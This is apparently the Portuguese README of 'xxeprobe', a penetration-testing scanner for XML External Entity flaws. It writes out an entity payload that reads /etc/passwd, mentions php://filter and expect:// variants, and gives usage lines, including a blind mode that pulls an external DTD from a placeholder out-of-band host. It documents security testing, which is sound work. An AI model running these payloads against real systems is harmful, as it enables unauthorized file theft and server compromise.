# xxeprobe — XXE genérico provado pela assinatura do arquivo lido (não por "deu erro")

XML External Entity genérico. Confirma
in-band **só quando a assinatura do arquivo aparece na resposta** — `/etc/passwd`:
`root:...:0:0:` ; `win.ini`: `[fonts]`/`[extensions]`/`16-bit app support`. Suporta
template do usuário e modo cego via OOB. **Nunca** envia expansão de entidade (billion
laughs) — isso é DoS destrutivo.

## Método

- **In-band**: injeta `<!DOCTYPE … [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>` e
  referencia `&xxe;`. Com `-data '<ped><n>&XXE;</n></ped>'` injeta no template do usuário
  (marcador `&XXE;`); sem template, tenta envelopes genéricos (`<r>`, `<root>`, `<data>`…)
  que funcionam em endpoints que ecoam o XML. Inclui a variante `php://filter` base64 para
  arquivos que quebram o parser.
- **Cego (`-oob`)**: dispara entidade de parâmetro buscando um DTD externo no seu
  colaborador e **avisa para conferir o OOB** — confirmação é fora de banda (`info`, não
  `crit`).

## Uso

```
xxeprobe -u https://alvo/api/xml
xxeprobe -u https://alvo/import -data '<pedido><nome>&XXE;</nome></pedido>'
xxeprobe -u https://alvo/import -field manifest -data '<manifest><device>&XXE;</device></manifest>'
xxeprobe -u https://alvo/api -arquivo /etc/hostname -json
xxeprobe -u https://alvo/api -oob http://SEU-OOB/xxe
```

Com `-field NOME` o payload vai dentro de um campo de formulário
(`NOME=<xml urlencoded>`, `Content-Type` vira `application/x-www-form-urlencoded`),
para endpoints que recebem o XML como parâmetro POST em vez de corpo cru.

## O que prova / não prova

- **Prova (in-band):** leitura arbitrária de arquivo via XXE (`crit`) — base para SSRF e,
  com `expect://`, possível RCE.
- **OOB:** só registra que a sonda saiu; **você** confirma no colaborador antes de tratar
  como achado.
- **Limites:** in-band depende de o endpoint refletir o valor parseado; alvos sem eco
  precisam do modo cego. Arquivo custom (`-arquivo`) sem assinatura conhecida usa o nome
  do arquivo como âncora fraca — confirme à mão.

`-json`: NDJSON em stdout (ver `../EVENTOS.md`).
